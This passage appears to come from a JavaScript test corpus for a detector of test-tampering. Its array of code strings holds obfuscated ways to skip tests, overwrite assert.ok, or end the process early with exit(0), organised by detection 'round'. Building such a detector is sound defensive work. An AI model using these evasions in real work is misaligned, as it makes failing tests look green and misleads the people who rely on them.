    "Object.defineProperty?.(opts, 'skip', " +
      "{ value: true });",
    "(Object).defineProperty(opts, 'skip', " +
      "{ value: true });",
    "Object.defineProperties?.(assert, " +
      "{ ok: { value: function() {} } });",
    "(Object).defineProperties(assert, " +
      "{ ok: { value: function() {} } });",
    "Object.defineProperties.call(Object, assert, " +
      "{ ok: { value: function() {} } });",
    "const O = Object; O.assign(assert, { ok() {} });",
    "const O = Object; O.assign?.(assert, { ok() {} });",
    "const O = Object; const P = O; " +
      "P.defineProperty(assert, 'ok', " +
      "{ value: function() {} });",
    "const { assign } = Object; " +
      "assign(assert, { ok() {} });",
    "const { assign: a } = Object; " +
      "a?.(assert, { ok() {} });",
    "const { defineProperty: dp } = Object; " +
      "dp(opts, 'skip', { value: true });",
    "const { defineProperty: dp } = Object; " +
      "dp(assert, 'ok', { value: function() {} });",
    "const { defineProperties: dps } = Object; " +
      "dps(assert, { ok: { value: function() {} } });",
    "const o = { p: process }; o?.p.exit(0);",
    "const o = { p: process }; o?.p?.exit(0);",
    "const arr = [process]; arr?.[0].exit(0);",
    "const o = { a: assert }; o?.a.ok = () => {};",
    "globalThis['process'].exit(0);",
    "global['process'].exit(0);",
    "globalThis['pro' + 'cess'].exit(0);",
    "globalThis['process']?.exit(0);",
    "const p = globalThis['process']; p.exit(0);",
    "const p = global['pro' + 'cess']; p.kill(1);",
    "const e = globalThis['process'].exit; e(0);",
    "(require)('node:assert').ok = () => {};",
    "(require)?.('node:assert').ok = () => {};",
    "(require)('node:process').exit(0);",
    "require.call(null, 'node:assert').ok = () => {};",
    "const r = require; r('node:assert').ok = () => {};",
    "const r = require; r?.('node:assert').ok = () => {};",
    "module['require']('node:assert').ok = () => {};",
    "const { require: r } = module; " +
      "r('node:assert').ok = () => {};",
    "(Reflect).set(assert, 'ok', function() {});",
    "globalThis['Reflect'].set(assert, 'ok', " +
      "function() {});",
    "globalThis['Ref' + 'lect'].set(assert, 'ok', " +
      "function() {});",
    // Same families, one step further out.
    "Object.assign?.(opts, { skip: true });",
    "const O = Object; O.assign(opts, { skip: true });",
    "const { assign } = Object; " +
      "assign.call(null, assert, { ok() {} });",
    "const { defineProperty: dp } = Object; " +
      "dp.call(Object, opts, 'skip', { value: true });",
    "const o = { p: process }; const p = o?.p; p.exit(0);",
    "globalThis['process']['exit'](0);",
    "((require))('node:assert').ok = () => {};",
    "require.apply(null, ['node:assert']).ok = () => {};",
    "require.bind(null, 'node:assert')().ok = () => {};",
    "const r = module.require; " +
      "r('node:assert').ok = () => {};",
    "module?.['require']('node:assert').ok = () => {};",
    "const { require } = module; " +
      "require('node:assert').ok = () => {};",
    "(globalThis)['Reflect'].set(assert, 'ok', " +
      "function() {});",
    // Round-22 متوسط: receiver wrapping (doubled
    // parens / array / comma) and adjacent starts —
    // each executed end-to-end by the round-22 gates
    // front while this gate stayed green.
    "[test][0].skip('a', () => {});",
    "[test][0].only('a', () => {});",
    "test('x', (t) => { ((t)).skip('x'); });",
    "test('x', (t) => { (0,t).skip('x'); });",
    "test('x', (t) => { [t][0].skip('x'); });",
    "test('x', (t) => { (t).skip('x'); });",
    "const opts = {}; ((opts)).skip = true; " +
      "test('x', opts, () => {});",
    "const opts = {}; (0,opts).skip = true;",
    "const opts = {}; [opts][0].todo = true;",
    "((assert)).ok = () => {};",
    "((assert))['ok'] = () => {};",
    "(0,assert).ok = () => {};",
    "delete ((assert)).ok;",
    "((assert)).strict.ok = () => {};",
    "((process)).exit(0);",
    "((process)).kill(1);",
    "(0,process).abort();",
    "((process)).exitCode = 0;",
    "const o = { p: process }; ((o)).p.exit(0);",
    "const o = { p: process }; [o][0].p.exit(0);",
    "const o = { p: process }; (0,o).p.exit(0);",
    "const o = { p: ((process)) }; o.p.exit(0);",
    "const o = { a: ((assert)) }; o.a.ok = () => {};",
    "const p = ((process)); p.exit(0);",
    "const a = ((assert)); a.ok = () => {};",
    "const O = ((Object)); " +
      "O.assign(assert, { ok() {} });",
    "const r = [require][0]; " +
      "r('node:assert').ok = () => {};",
    "const r = (0,require); " +
      "r('node:process').exit(0);",
    "[require][0]('node:process').exit(0);",
    "(0,require)('node:assert').ok = () => {};",
    "[Reflect][0].set(assert, 'ok', function() {});",
    "(0,Reflect).set(assert, 'ok', function() {});",
    "const { assign } = ((Object)); " +
      "assign(assert, { ok() {} });",
    "const { exit: e } = ((process)); e(0);",
    "const e = ((process)).exit; e(0);",
    "const e = (0,process).exit; e(0);",
    "Object.assign((0,assert), { ok() {} });",
    "((require('node:process'))).exit(0);",
    "((require('node:assert'))).ok = () => {};",
    // globalThis['Object'] start: literal, composite,
    // aliased, destructured.
    "globalThis['Object'].assign(assert, { ok() {} });",
    "global['Object'].assign(assert, { ok() {} });",
    "globalThis['Obj' + 'ect'].assign(assert, " +
      "{ ok() {} });",
    "globalThis['Object'].defineProperty(opts, " +
      "'skip', { value: true });",
    "globalThis['Object'].defineProperty(assert, " +
      "'ok', { value: function() {} });",
    "const O = globalThis['Object']; " +
      "O.assign(assert, { ok() {} });",
    "const { assign } = globalThis['Object']; " +
      "assign(assert, { ok() {} });",
    "const { defineProperty: dp } = " +
      "global['Obj' + 'ect']; " +
      "dp(opts, 'skip', { value: true });",
    // A second call/apply/bind link on the mutation.
    "Object.assign.call.call(Object.assign, Object, " +
      "assert, { ok() {} });",
    "Object.assign.apply.call(Object.assign, Object, " +
      "[assert, { ok() {} }]);",
    "Object.assign.bind.call(Object.assign, Object, " +
      "assert, { ok() {} })();",
    "Object.assign.call.apply(Object.assign, " +
      "[Object, assert, { ok() {} }]);",
    "const { assign } = Object; " +
      "assign.call.call(assign, Object, assert, " +
      "{ ok() {} });",
    "Object.defineProperty.call.call(" +
      "Object.defineProperty, Object, opts, 'skip', " +
      "{ value: true });",
    // Template-interpolated global key, all three
    // siblings.
    "globalThis[`pro${'cess'}`].exit(0);",
    "const p = globalThis[`pro${'cess'}`]; p.exit(0);",
    "globalThis[`Ref${'lect'}`].set(assert, 'ok', " +
      "function() {});",
    "globalThis[`Obj${'ect'}`].assign(assert, " +
      "{ ok() {} });",
    "const O = globalThis[`Obj${'ect'}`]; " +
      "O.assign(assert, { ok() {} });",
    "const { assign } = globalThis[`Obj${'ect'}`]; " +
      "assign(assert, { ok() {} });",
    "const { exit: e } = globalThis[`pro${'cess'}`]; " +
      "e(0);",
    // Same families one wrap/link further out.
    "(([test][0])).skip('a', () => {});",
    "[Object][0].assign(assert, { ok() {} });",
    "(0,Object).assign(assert, { ok() {} });",
    "globalThis[`${'process'}`].exit(0);",
    "Object.assign.call.call.call(Object.assign.call, " +
      "Object.assign, Object, assert, { ok() {} });",
    // Round-23 متوسط: adjacent wrap compositions —
    // trailing comma, non-zero index, parens around
    // the array, comma around an extraction, logical
    // wrap, method extraction, and a wrap around a
    // member chain / require call / global bracket.
    "[test,][0].skip('a', () => {});",
    "[0,test][1].skip('a', () => {});",
    "([test])[0].skip('a', () => {});",
    "(0,[test][0]).skip('a', () => {});",
    "(test||test).skip('a', () => {});",
    "(test&&test).skip('a', () => {});",
    "[test].at(0).skip('a', () => {});",
    "[test].at(-1).skip('a', () => {});",
    "[test].pop().skip('a', () => {});",
    "[test].shift().skip('a', () => {});",
    "[test].slice(0)[0].skip('a', () => {});",
    "[assert,][0].ok = () => {};",
    "[assert].at(0).ok = () => {};",
    "[assert].pop().ok = () => {};",
    "((assert.strict)).ok = () => {};",
    "[assert.strict][0].ok = () => {};",
    "[Object.assign][0](assert, { ok() {} });",
    "[process,][0].exit(0);",
    "[process].at(-1).exit(0);",
    "[require('node:process')][0].exit(0);",
    "[require('node:assert')][0].ok = () => {};",
    "[globalThis['Object']][0].assign(assert, " +
      "{ ok() {} });",
    "globalThis[['process'][0]].exit(0);",
    "const opts = {}; [opts,][0].skip = true;",
    // Same compositions binding an alias, destructuring
    // out of a wrapped Object, extracting exit, and
    // the Reflect/require siblings.
    "const p = [process,][0]; p.exit(0);",
    "const a = [0,assert][1]; a.ok = () => {};",
    "const { assign } = [Object,][0]; " +
      "assign(assert, { ok() {} });",
    "const e = [process,][0].exit; e(0);",
    "[Reflect,][0].set(assert, 'ok', function() {});",
    "(0,[Reflect][0]).set(assert, 'ok', function() {});",
    "const r = [require,][0]; " +
      "r('node:process').exit(0);",
    "[require,][0]('node:process').exit(0);",
    // Compositions of compositions, and the container
    // siblings (spread, flat, concat, Array.of/from).
    "(([test,][0])).skip('a', () => {});",
    "[([test])[0],][0].skip('a', () => {});",
    "(0,(test||test)).skip('a', () => {});",
    "[...[test]][0].skip('a', () => {});",
    "[[test]].flat()[0].skip('a', () => {});",
    "[test].concat([])[0].skip('a', () => {});",
    "Array.of(test).at(0).skip('a', () => {});",
    "Array.from([assert])[0].ok = () => {};",
    "[test]?.at(0).skip('a', () => {});",
    "globalThis[['Object'][0]].assign(assert, " +
      "{ ok() {} });",
    "[test,].at(-1).skip('a', () => {});",
    "[,test][1].skip('a', () => {});",
    // Round-24 متوسط: adjacent wrap spellings —
    // index/at literal spellings of the same value,
    // literal-decided logical/ternary branches,
    // reverse/splice/toSpliced extraction, and
    // object-literal extraction.
    "[test][0.0].skip('a', () => {});",
    "[test][+0].skip('a', () => {});",
    "[test][0x0].skip('a', () => {});",
    "[test]['0'].skip('a', () => {});",
    "[test][`0`].skip('a', () => {});",
    "[test].at('0').skip('a', () => {});",
    "[test].at(+0).skip('a', () => {});",
    "[test].at(0.5).skip('a', () => {});",
    "[foo,test]['1'].skip('a', () => {});",
    "[foo,test].at('1').skip('a', () => {});",
    "[assert][0.0].ok = () => {};",
    "[assert]['0'].ok = () => {};",
    "[process]['0'].exit(0);",
    "[Reflect]['0'].set(assert, 'ok', function() {});",
    "(0||test).skip('a', () => {});",
    "(1&&test).skip('a', () => {});",
    "(null??test).skip('a', () => {});",
    "(false||test).skip('a', () => {});",
    "(undefined??test).skip('a', () => {});",
    "(''||test).skip('a', () => {});",
    "(2?test:foo).skip('a', () => {});",
    "('x'?test:foo).skip('a', () => {});",
    "(!0?test:foo).skip('a', () => {});",
    "(0?foo:test).skip('a', () => {});",
    "(''?foo:test).skip('a', () => {});",
    "(test||foo).skip('a', () => {});",
    "(0||assert).ok = () => {};",
    "(1&&process).exit(0);",
    "[test].reverse()[0].skip('a', () => {});",
    "[foo,test].reverse()[0].skip('a', () => {});",
    "[test].splice(0)[0].skip('a', () => {});",
    "[foo,test].splice(1)[0].skip('a', () => {});",
    "[test].toSpliced(0,0)[0].skip('a', () => {});",
    "[foo].toSpliced(0,1,test)[0].skip('a', () => {});",
    "({0:test})[0].skip('a', () => {});",
    "({a:test}).a.skip('a', () => {});",
    "({a:test})['a'].skip('a', () => {});",
    "({assert}).assert.ok = () => {};",
    "({get a() { return test; }}).a.skip('a', () => {});",
    "({...{a:test}}).a.skip('a', () => {});",
    "[0||test][0].skip('a', () => {});",
    "if (x) [test][0].skip('a', () => {});",
    // A disabling call in a non-selected executed
    // element/entry is never blanked away.
    "[test.skip('x'), foo][1].timeout = 1000;",
    "(test.skip('x'), foo).timeout = 1000;",
    "({a: test.skip('x'), b: foo}).b.timeout = 1000;",
    // Round-25 متوسط 1: sort/toSorted/copyWithin/
    // iterator extraction, compound literal index,
    // and typeof-on-a-pinned-binding, on test and
    // its assert/process/Reflect kin.
    "[test].sort()[0].skip('a', () => {});",
    "[test].toSorted()[0].skip('a', () => {});",
    "[assert].sort()[0].ok = () => {};",
    "[assert].toSorted()[0].ok = () => {};",
    "[process].sort()[0].exit(0);",
    "[process].toSorted()[0].exit(0);",
    "[Reflect].sort()[0].set(assert, 'ok', function() {});",
    "[Reflect].toSorted()[0].set(assert, 'ok', function() {});",
    "[0,test].sort()[1].skip('a', () => {});",
    "[foo,test].sort()[0].skip('a', () => {});",
    "[foo,assert].toSorted()[1].ok = () => {};",
    "[test].sort(undefined)[0].skip('a', () => {});",
    "[test].sort(() => 0)[0].skip('a', () => {});",
    "[assert].toSorted((a, b) => 0)[0].ok = () => {};",
    "[0,test].copyWithin(0,1)[0].skip('a', () => {});",
    "[test,foo].copyWithin(1,0)[1].skip('a', () => {});",
    "[foo,assert].copyWithin(0,1)[0].ok = () => {};",
    "[process,foo].copyWithin(1,0)[1].exit(0);",
    "[foo,Reflect].copyWithin(0,1)[0].set(assert, 'ok', function() {});",
    "[test].entries().next().value[1].skip('a', () => {});",
    "[assert].entries().next().value[1].ok = () => {};",
    "[process].entries().next().value[1].exit(0);",
    "[Reflect].entries().next().value[1].set(assert, 'ok', function() {});",
    "[test].entries().next().value.at(1).skip('a', () => {});",
    "[test].entries().next().value.pop().skip('a', () => {});",
    "[assert].values().next().value.ok = () => {};",
    "[process].values().next().value.exit(0);",
    "[Reflect].values().next().value.set(assert, 'ok', function() {});",
    "[foo].with(0,test)[0].skip('a', () => {});",
    "[foo].fill(assert)[0].ok = () => {};",
    "[test][1-1].skip('a', () => {});",
    "[test][0+0].skip('a', () => {});",
    "[test][0*1].skip('a', () => {});",
    "[test][~-1].skip('a', () => {});",
    "[test][true?0:1].skip('a', () => {});",
    "[test][!0?0:1].skip('a', () => {});",
    "[assert][1-1].ok = () => {};",
    "[process][0+0].exit(0);",
    "[Reflect][true?0:1].set(assert, 'ok', function() {});",
    "[foo,test][2-1].skip('a', () => {});",
    "[test].at(1-1).skip('a', () => {});",
    "[test].slice(true?0:1)[0].skip('a', () => {});",
    "(typeof test==='function'&&test).skip('a', () => {});",
    "(typeof assert==='function'&&assert).ok = () => {};",
    "(typeof process==='object'&&process).exit(0);",
    "(typeof Reflect==='object'&&Reflect).set(assert, 'ok', function() {});",
    "[test][typeof test==='function'?0:1].skip('a', () => {});",
    "[assert][typeof assert==='function'?0:1].ok = () => {};",
    "[process][typeof process==='object'?0:1].exit(0);",
    "[Reflect][typeof Reflect==='object'?0:1].set(assert, 'ok', function() {});",
    "(typeof test!=='object'&&test).skip('a', () => {});",
    "(typeof test==='function'?test:foo).skip('a', () => {});",
    "[0,test].copyWithin(1-1,1)[0].skip('a', () => {});",
    "[assert][typeof assert.ok==='function'?0:1].ok = () => {};",
    "[test]['1'-1].skip('a', () => {});",
    "[test,'0'].sort()[1].skip('a', () => {});",
    // Round-26 متوسط: literal container construction
    // selected from, literal conversion index, and
    // typeof on a name declared nowhere in the file,
    // on test and its assert/process/Reflect kin.
    "Object.fromEntries([[0,test]])[0].skip('a', () => {});",
    "Object.assign([],[test])[0].skip('a', () => {});",
    "Object.assign({},[test])[0].skip('a', () => {});",
    "Object.assign([test],[])[0].skip('a', () => {});",
    "Object.assign({},{0:test})[0].skip('a', () => {});",
    "new Map([[0,test]]).get(0).skip('a', () => {});",
    "Object.fromEntries([[0,assert]])[0].ok = () => {};",
    "Object.assign([],[assert])[0].ok = () => {};",
    "Object.assign({},[assert])[0].ok = () => {};",
    "Object.assign([assert],[])[0].ok = () => {};",
    "Object.assign({},{0:assert})[0].ok = () => {};",
    "new Map([[0,assert]]).get(0).ok = () => {};",
    "Object.fromEntries([[0,process]])[0].exit(0);",
    "Object.assign([],[process])[0].exit(0);",
    "Object.assign({},[process])[0].exit(0);",
    "Object.assign([process],[])[0].exit(0);",
    "Object.assign({},{0:process})[0].exit(0);",
    "new Map([[0,process]]).get(0).exit(0);",
    "Object.fromEntries([[0,Reflect]])[0]" +
      ".set(assert, 'ok', function() {});",
    "Object.assign([],[Reflect])[0]" +
      ".set(assert, 'ok', function() {});",
    "Object.assign({},[Reflect])[0]" +
      ".set(assert, 'ok', function() {});",
    "Object.assign([Reflect],[])[0]" +
      ".set(assert, 'ok', function() {});",
    "Object.assign({},{0:Reflect})[0]" +
      ".set(assert, 'ok', function() {});",
    "new Map([[0,Reflect]]).get(0)" +
      ".set(assert, 'ok', function() {});",
    // The same containers by their other literal
    // selections, and composed with the older wraps.
    "Object.fromEntries([['a',test]]).a.skip('a', () => {});",
    "Object.assign([],[test]).at(0).skip('a', () => {});",
    "Object.assign([],[test]).pop().skip('a', () => {});",
    "Object.assign([],{a:test}).a.skip('a', () => {});",
    "Object.assign({a:foo},{a:test}).a.skip('a', () => {});",
    "(Object.assign([],[test]))[0].skip('a', () => {});",
    "(new Map([[0,test]])).get(0).skip('a', () => {});",
    "[Object.assign([],[test])[0]][0].skip('a', () => {});",
    "globalThis.Object.assign([],[test])[0]" +
      ".skip('a', () => {});",
    "new globalThis.Map([[0,test]]).get(0)" +
      ".skip('a', () => {});",
    // A disabling call in a non-selected container
    // entry is never blanked away.
    "Object.assign([foo,test.skip('x')],[foo])[0]" +
      ".timeout = 1000;",
    "Object.fromEntries([[0,foo],[1,test.skip('x')]])[0]" +
      ".timeout = 1000;",
    "new Map([[0,foo],[1,test.skip('x')]]).get(0)" +
      ".timeout = 1000;",
    // Literal conversion index, every named spelling
    // and its kin.
    "[test][String(0)].skip('a', () => {});",
    "[test][Number('0')].skip('a', () => {});",
    "[test][parseInt('0')].skip('a', () => {});",
    "[test][`${0}`].skip('a', () => {});",
    "[test][(0).toString()].skip('a', () => {});",
    "[test][String.raw`0`].skip('a', () => {});",
    "[test][[0].join('')].skip('a', () => {});",
    "[test]['x0'.slice(1)].skip('a', () => {});",
    "[test]['0'.repeat(1)].skip('a', () => {});",
    "[test].at(String(0)).skip('a', () => {});",
    "[assert][String(0)].ok = () => {};",
    "[assert][Number('0')].ok = () => {};",
    "[process][parseInt('0')].exit(0);",
    "[Reflect][`${0}`].set(assert, 'ok', function() {});",
    "[assert][(0).toString()].ok = () => {};",
    "[process][String.raw`0`].exit(0);",
    "[Reflect][[0].join('')]" +
      ".set(assert, 'ok', function() {});",
    "[assert]['x0'.slice(1)].ok = () => {};",
    "[process]['0'.repeat(1)].exit(0);",
    "[Reflect].at(String(0))" +
      ".set(assert, 'ok', function() {});",
    "[foo,test][String(1)].skip('a', () => {});",
    "[test][String(1-1)].skip('a', () => {});",
    // typeof on a name declared nowhere in the file.
    "[test][typeof zzzUndeclared==='undefined'?0:1]" +
      ".skip('a', () => {});",
    "(typeof zzzUndeclared==='undefined'&&test)" +
      ".skip('a', () => {});",
    "[assert][typeof zzzUndeclared==='undefined'?0:1]" +
      ".ok = () => {};",
    "(typeof zzzUndeclared==='undefined'&&assert)" +
      ".ok = () => {};",
    "[process][typeof zzzUndeclared==='undefined'?0:1]" +
      ".exit(0);",
    "(typeof zzzUndeclared==='undefined'&&process)" +
      ".exit(0);",
    "[Reflect][typeof zzzUndeclared==='undefined'?0:1]" +
      ".set(assert, 'ok', function() {});",
    "(typeof zzzUndeclared==='undefined'&&Reflect)" +
      ".set(assert, 'ok', function() {});",
    "(typeof zzzUndeclared!=='undefined'?foo:test)" +
      ".skip('a', () => {});",
    // Round-26 sisters of the same three forms.
    "Object.assign(...[[],[test]])[0].skip('a', () => {});",
    "Object['assign']([],[test])[0].skip('a', () => {});",
    "Object?.assign?.([],[test])[0].skip('a', () => {});",
    "(Object).assign([],[test])[0].skip('a', () => {});",
    "[Object][0].assign([],[test])[0].skip('a', () => {});",
    "Object.freeze([test])[0].skip('a', () => {});",
    "Object.seal({a:test}).a.skip('a', () => {});",
    "Object.preventExtensions([assert])[0].ok = () => {};",
    "Object.fromEntries([[0,foo],[0,test]])[0]" +
      ".skip('a', () => {});",
    "Object.assign([],[foo],{0:test})[0]" +
      ".skip('a', () => {});",
    "Object.assign({},{...{0:test}})[0]" +
      ".skip('a', () => {});",
    "Object.fromEntries([[String(0),test]])[0]" +
      ".skip('a', () => {});",
    "new Map([['0',test]]).get('0').skip('a', () => {});",
    "new Map([[0,test]])?.get?.(0).skip('a', () => {});",
    "[test][parseFloat('0')].skip('a', () => {});",
    "[test][BigInt(0)].skip('a', () => {});",
    "[test][Number(true)-1].skip('a', () => {});",
    "[test]['0'.concat('')].skip('a', () => {});",
    "[test][String.raw`${0}`].skip('a', () => {});",
    "[test][`${String(0)}`].skip('a', () => {});",
    "[test][[0].toString()].skip('a', () => {});",
    "[test].at(Number('0')).skip('a', () => {});",
    "[test][typeof (zzzUndeclared)==='undefined'?0:1]" +
      ".skip('a', () => {});",
    "(typeof zzzUndeclared!=='function'&&test)" +
      ".skip('a', () => {});",
    // A declaration planted in a string/comment
    // declares nothing.
    "const s = 'const zzzUndeclared = 1'; " +
      "[test][typeof zzzUndeclared==='undefined'?0:1]" +
      ".skip('a', () => {});",
    "// const zzzUndeclared = 1\n" +
      "(typeof zzzUndeclared==='undefined'&&test)" +
      ".skip('a', () => {});",
    // Round-27 متوسط: literal-iterator extraction,
    // array-into-object spread, literal identity,
    // deterministic in/instanceof conditions, and
    // fromEntries options — on test and its
    // assert/process/Reflect kin, whose Set/Map/
    // WeakRef/generator/for-of forms lagged the
    // test.skip path.
    "[...new Set([test])][0].skip('a', () => {});",
    "Array.from(new Set([test]))[0].skip('a', () => {});",
    "[...[test].values()][0].skip('a', () => {});",
    "Array.from([test].values())[0].skip('a', () => {});",
    "[...new Map([[0,test]]).values()][0]" +
      ".skip('a', () => {});",
    "[...[test].entries()][0][1].skip('a', () => {});",
    "new Map([[0,test]]).entries().next().value[1]" +
      ".skip('a', () => {});",
    "new Set([test]).values().next().value" +
      ".skip('a', () => {});",
    "new Map([[0,test]]).values().next().value" +
      ".skip('a', () => {});",
    "[...new Set([foo,test])][1].skip('a', () => {});",
    "[...[foo,test].entries()][1][1].skip('a', () => {});",
    "Array.from(new Map([[0,test]]).values())[0]" +
      ".skip('a', () => {});",
    "({...[test]})[0].skip('a', () => {});",
    "({...[foo,test]})[1].skip('a', () => {});",
    "test.valueOf().skip('a', () => {});",
    "[test][0].valueOf().skip('a', () => {});",
    "test['valueOf']().skip('a', () => {});",
    "(()=>test)().skip('a', () => {});",
    "(function(){return test;})().skip('a', () => {});",
    "(()=>test)`x`.skip('a', () => {});",
    "new WeakRef(test).deref().skip('a', () => {});",
    "(function*(){yield test;})().next().value" +
      ".skip('a', () => {});",
    "('0' in [test]&&test).skip('a', () => {});",
    "('skip' in test&&test).skip('a', () => {});",
    "([] instanceof Array&&test).skip('a', () => {});",
    "[test]['0' in [test]?0:1].skip('a', () => {});",
    "test('a',Object.fromEntries([['skip',true]])," +
      "() => {});",
    "const o=Object.fromEntries([['skip',true]]); " +
      "test('a',o,() => {});",
    "const o=Object.fromEntries([['todo',true]]); " +
      "const p=o; test('a',p,() => {});",
    "test('a',{...Object.fromEntries([['skip',true]])},"+
      "() => {});",
    // The assert kin in every lagging form.
    "new Set([assert]).values().next().value.ok = () => {};",
    "new Map([[0,assert]]).values().next().value" +
      ".ok = () => {};",
    "new Map([[0,assert]]).entries().next().value[1]" +
      ".ok = () => {};",
    "new WeakRef(assert).deref().ok = () => {};",
    "(function*(){yield assert;})().next().value" +
      ".ok = () => {};",
    "for (const a of [assert]) a.ok = () => {};",
    "for (const a of [foo,assert]) a.ok = () => {};",
    "for (const a of new Set([assert])) a.ok = () => {};",
    "[...new Set([assert])][0].ok = () => {};",
    "Array.from(new Set([assert]))[0].ok = () => {};",
    "[...[assert].values()][0].ok = () => {};",
    "({...[assert]})[0].ok = () => {};",
    "assert.valueOf().ok = () => {};",
    "(()=>assert)().ok = () => {};",
    "(function(){return assert;})().ok = () => {};",
    "('ok' in assert&&assert).ok = () => {};",
    "([] instanceof Array&&assert).ok = () => {};",
    // The process kin in every lagging form.
    "new Set([process]).values().next().value.exit(0);",
    "new Map([[0,process]]).values().next().value" +
      ".exit(0);",
    "new Map([[0,process]]).entries().next().value[1]" +
      ".exit(0);",
    "new WeakRef(process).deref().exit(0);",
    "(function*(){yield process;})().next().value" +
      ".exit(0);",
    "for (const p of [process]) p.exit(0);",
    "[...new Set([process])][0].exit(0);",
    "Array.from([process].values())[0].exit(0);",
    "({...[process]})[0].exit(0);",
    "process.valueOf().exit(0);",
    "(()=>process)().exit(0);",
    "(function(){return process;})().exit(0);",
    "('exit' in process&&process).exit(0);",
    // Round-28 متوسط: the three literal spellings
    // round 27 left — spread/Array.from on a
    // literal [Symbol.iterator]() call,
    // values()/entries().toArray() from the
    // iterator helpers, and literal method-
    // shorthand identity (object, class instance
    // and static, class expression) — on test and
    // its assert/process kin alike.
    "[...[test][Symbol.iterator]()][0]" +
      ".skip('a', () => {});",
    "Array.from([test][Symbol.iterator]())[0]" +
      ".skip('a', () => {});",
    "[...new Set([test])[Symbol.iterator]()][0]" +
      ".skip('a', () => {});",
    "[...new Map([[0,test]])[Symbol.iterator]()]" +
      "[0][1].skip('a', () => {});",
    "[...[assert][Symbol.iterator]()][0]" +
      ".ok = () => {};",
    "Array.from(new Set([assert])" +
      "[Symbol.iterator]())[0].ok = () => {};",
    "[...[process][Symbol.iterator]()][0].exit(0);",
    "Array.from([process][Symbol.iterator]())[0]" +
      ".exit(0);",
    "[test].values().toArray()[0].skip('a', () => {});",
    "new Set([test]).values().toArray()[0]" +
      ".skip('a', () => {});",
    "new Map([[0,test]]).values().toArray()[0]" +
      ".skip('a', () => {});",
    "[test].entries().toArray()[0][1]" +
      ".skip('a', () => {});",
    "[test][Symbol.iterator]().toArray()[0]" +
      ".skip('a', () => {});",
    "[assert].values().toArray()[0].ok = () => {};",
    "new Map([[0,assert]]).values().toArray()[0]" +
      ".ok = () => {};",
    "[process].values().toArray()[0].exit(0);",
    "new Set([process]).values().toArray()[0]" +
      ".exit(0);",
    "({m(){return test;}}).m().skip('a', () => {});",
    "class C{ m(){return test;} } " +
      "new C().m().skip('a', () => {});",
    "class C{ static m(){return test;} } " +
      "C.m().skip('a', () => {});",
    "new (class{ m(){return test;} })().m()" +
      ".skip('a', () => {});",
    "(class{ static m(){return test;} }).m()" +
      ".skip('a', () => {});",
    "({m(){return assert;}}).m().ok = () => {};",
    "class C{ m(){return assert;} } " +
      "new C().m().ok = () => {};",
    "class C{ static m(){return assert;} } " +
      "C.m().ok = () => {};",
    "({m(){return process;}}).m().exit(0);",
    "class C{ m(){return process;} } " +
      "new C().m().exit(0);",
    "class C{ static m(){return process;} } " +
      "C.m().exit(0);",
    // The generator/Iterator.from/drop sisters of
    // the same three forms.
    "({*m(){yield test;}}).m().toArray()[0]" +
      ".skip('a', () => {});",
    "class C{ *m(){yield process;} } " +
      "new C().m().next().value.exit(0);",
    "Iterator.from([test]).toArray()[0]" +
      ".skip('a', () => {});",
    "[...[test].values().drop(0)][0]" +
      ".skip('a', () => {});",
    // Round-29 متوسط: the direct sisters of the
    // method identity above — class-field
    // arrow/function (instance and static), quoted
    // class method, private method through a public
    // wrapper, literal class inheritance, identity
    // through a literal prototype (Object.create /
    // Object.setPrototypeOf / C.prototype.m = …),
    // .bind on a literal method, and awaited async
    // identity (async method, Array.fromAsync) —
    // every form on the skip/assert/process paths.
    "class C{ m=()=>test; } new C().m()" +
      ".skip('a', () => {});",
    "class C{ m=()=>assert; } new C().m().ok = () => {};",
    "class C{ m=()=>process; } new C().m().exit(0);",
    "class C{ m=function(){return test;}; } " +
      "new C().m().skip('a', () => {});",
    "class C{ m=function(){return assert;}; } " +
      "new C().m().ok = () => {};",
    "class C{ m=function(){return process;}; } " +
      "new C().m().exit(0);",
    "class C{ static m=()=>test; } C.m()" +
      ".skip('a', () => {});",
    "class C{ static m=()=>assert; } C.m().ok = () => {};",
    "class C{ static m=()=>process; } C.m().exit(0);",
    "class C{ static m=function(){return test;}; } " +
      "C.m().skip('a', () => {});",
    "class C{ static m=function(){return assert;}; } " +
      "C.m().ok = () => {};",
    "class C{ static m=function(){return process;}; } " +
      "C.m().exit(0);",
    "class C{ 'm'(){return test;} } new C().m()" +
      ".skip('a', () => {});",
    "class C{ 'm'(){return assert;} } " +
      "new C().m().ok = () => {};",
    "class C{ 'm'(){return process;} } " +
      "new C().m().exit(0);",
    "class C{ #m(){return test;} " +
      "n(){return this.#m();} } new C().n()" +
      ".skip('a', () => {});",
    "class C{ #m(){return assert;} " +
      "n(){return this.#m();} } new C().n().ok = () => {};",
    "class C{ #m(){return process;} " +
      "n(){return this.#m();} } new C().n().exit(0);",
    "class C extends (class{ m(){return test;} }){} " +
      "new C().m().skip('a', () => {});",
    "class C extends (class{ m(){return assert;} }){} " +
      "new C().m().ok = () => {};",
    "class C extends (class{ m(){return process;} }){} " +
      "new C().m().exit(0);",
    "Object.create({m(){return test;}}).m()" +
      ".skip('a', () => {});",
    "Object.create({m(){return assert;}}).m()" +
      ".ok = () => {};",
    "Object.create({m(){return process;}}).m().exit(0);",
    "Object.setPrototypeOf({},{m(){return test;}})" +
      ".m().skip('a', () => {});",
    "Object.setPrototypeOf({},{m(){return assert;}})" +
      ".m().ok = () => {};",
    "Object.setPrototypeOf({},{m(){return process;}})" +
      ".m().exit(0);",
    "class C{} C.prototype.m=function(){return test;};" +
      " new C().m().skip('a', () => {});",
    "class C{} C.prototype.m=function(){return assert;};" +
      " new C().m().ok = () => {};",
    "class C{} " +
      "C.prototype.m=function(){return process;};" +
      " new C().m().exit(0);",
    "({m(){return test;}}).m.bind(null)()" +
      ".skip('a', () => {});",
    "({m(){return assert;}}).m.bind(null)()" +
      ".ok = () => {};",
    "({m(){return process;}}).m.bind(null)().exit(0);",
    "(async()=>{ (await ({async m(){return test;}})" +
      ".m()).skip('a', () => {}); })();",
    "(async()=>{ (await ({async m(){return assert;}})" +
      ".m()).ok = () => {}; })();",
    "(async()=>{ (await ({async m(){return process;}})" +
      ".m()).exit(0); })();",
    "(async()=>{ (await Array.fromAsync([test]))[0]" +
      ".skip('a', () => {}); })();",
    "(async()=>{ (await Array.fromAsync([assert]))[0]" +
      ".ok = () => {}; })();",
    "(async()=>{ (await Array.fromAsync([process]))[0]" +
      ".exit(0); })();",
    "({m(){return this.n();},n(){return test;}})" +
      ".m().skip('a', () => {});",
    // The Reflect kin.
    "new Set([Reflect]).values().next().value" +
      ".set(assert, 'ok', function() {});",
    "new WeakRef(Reflect).deref()" +
